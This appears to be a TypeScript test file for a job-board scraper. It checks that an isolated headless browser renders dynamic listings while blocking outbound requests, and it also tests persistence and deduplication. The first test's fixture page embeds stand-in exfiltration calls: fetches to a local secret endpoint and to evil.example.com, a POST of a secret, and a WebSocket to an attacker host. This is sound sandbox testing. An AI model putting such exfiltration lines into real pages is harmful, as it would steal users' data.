import test from 'node:test';
import assert from 'node:assert/strict';
import { renderIsolated } from '../../packages/source-adapters/src/browser.js';
import { SafeTransport } from '../../packages/source-adapters/src/transport.js';
import { parsePage } from '../../packages/source-adapters/src/html.js';
import type { Source } from '../../packages/domain/src/index.js';
import { readFileSync } from 'node:fs';
import { MonitoringWorker } from '../../apps/worker/src/worker.js';
import { NOW, profileInput, testStore } from '../helpers.js';

test('M2 isolated Chromium executes dynamic fixture but blocks private/external/POST/background egress', { timeout: 40000 }, async () => {
  const source: Source = { id: 'employer', employer: 'Fixture', origin: 'https://careers.example.com', careersPath: '/jobs', ownershipEvidence: 'Synthetic fixture, not real employer evidence', approved: true, live: { adapter: 'browser-html', entryUrl: 'https://careers.example.com/jobs', paths: ['/jobs'] } };
  const dispatched: string[] = [];
  const transport = new SafeTransport(source, AbortSignal.timeout(30000), { resolve: async () => [{ address: '8.8.8.8', family: 4 }], dispatch: async url => {
    dispatched.push(url.toString());
    const job = { '@type': 'JobPosting', identifier: 'dynamic-1', url: '/jobs/dynamic-1', title: 'Dynamic Engineer', description: 'Complete dynamically inserted TypeScript description', jobLocation: { address: { addressLocality: 'Chicago', addressCountry: 'US' } } };
    return { status: 200, headers: { 'content-type': 'text/html' }, body: `<html><body><script>
      fetch('http://127.0.0.1:3000/secret').catch(()=>{});fetch('https://evil.example.com/steal').catch(()=>{});
      fetch('/jobs/write',{method:'POST',body:'secret'}).catch(()=>{});
      navigator.serviceWorker.register('/jobs/sw.js').catch(()=>{});
      try{new WebSocket('wss://evil.example.com/socket')}catch{}
      setTimeout(()=>{const s=document.createElement('script');s.type='application/ld+json';s.textContent=${JSON.stringify(JSON.stringify(job))};document.head.append(s)},100);
      </script></body></html>` };
  } });
  const result = await renderIsolated(source, transport, source.live!.entryUrl);
  assert.equal(parsePage(source, result.url, result.body).listings[0]?.employerJobId, 'dynamic-1');
  assert.deepEqual(dispatched, [source.live!.entryUrl]);
});
test('hybrid dynamic employer list plus saved real detail persists unknown-date discovery, checkpoints and dedup', { timeout: 40000 }, async () => {
  const store = await testStore();
  try {
    const input = profileInput(); input.titles = ['account']; input.country = 'GB'; input.locations = ['London']; input.requiredKeywords = [];
    input.sources = [{ id: 'spotify', employer: 'Spotify', origin: 'https://www.lifeatspotify.com', careersPath: '/jobs', ownershipEvidence: 'Offline saved employer detail replay, synthetic rendered search, zero employer requests', approved: true,
      live: { adapter: 'browser-html', entryUrl: 'https://www.lifeatspotify.com/jobs', paths: ['/jobs'] } }];
    const saved = JSON.parse(readFileSync('tests/fixtures/spotify-detail-real.json', 'utf8')); const requests: string[] = [];
    const transport = { resolve: async () => [{ address: '8.8.8.8', family: 4 }], dispatch: async (url: URL) => {
      requests.push(url.href); return { status: 200, headers: { 'content-type': 'text/html' }, body: url.pathname === '/jobs'
        ? '<html><head></head><body><script>setTimeout(()=>{const d=document.createElement("div");d.setAttribute("data-info","account-executive-commercial-spotify-technology-3");document.body.append(d)},50)</script></body></html>'
        : `<script id="__NEXT_DATA__" type="application/json">${JSON.stringify({ props: { pageProps: saved } })}</script>` };
    } };
    const p = await store.createProfile(input, NOW); await store.enqueue(p._id, 'rendered-first', NOW);
    assert.equal((await new MonitoringWorker(store, { clock: () => NOW, transport }).tick()).processingFailed, false);
    assert.equal(await store.observations.countDocuments(), 1); assert.equal(await store.items.countDocuments(), 0); assert.equal((await store.reports.findOne())?.discoveredJobCount, 1);
    assert.equal((await store.discoveryCheckpoints(p)).spotify?.cycleComplete, true); assert.ok(requests.every(url => url.startsWith('https://www.lifeatspotify.com/jobs')));
    await store.enqueue(p._id, 'rendered-second', NOW); await new MonitoringWorker(store, { clock: () => NOW, transport }).tick();
    assert.equal(await store.observations.countDocuments(), 1); assert.equal(await store.reports.countDocuments(), 2);
  } finally { await store.close(); }
});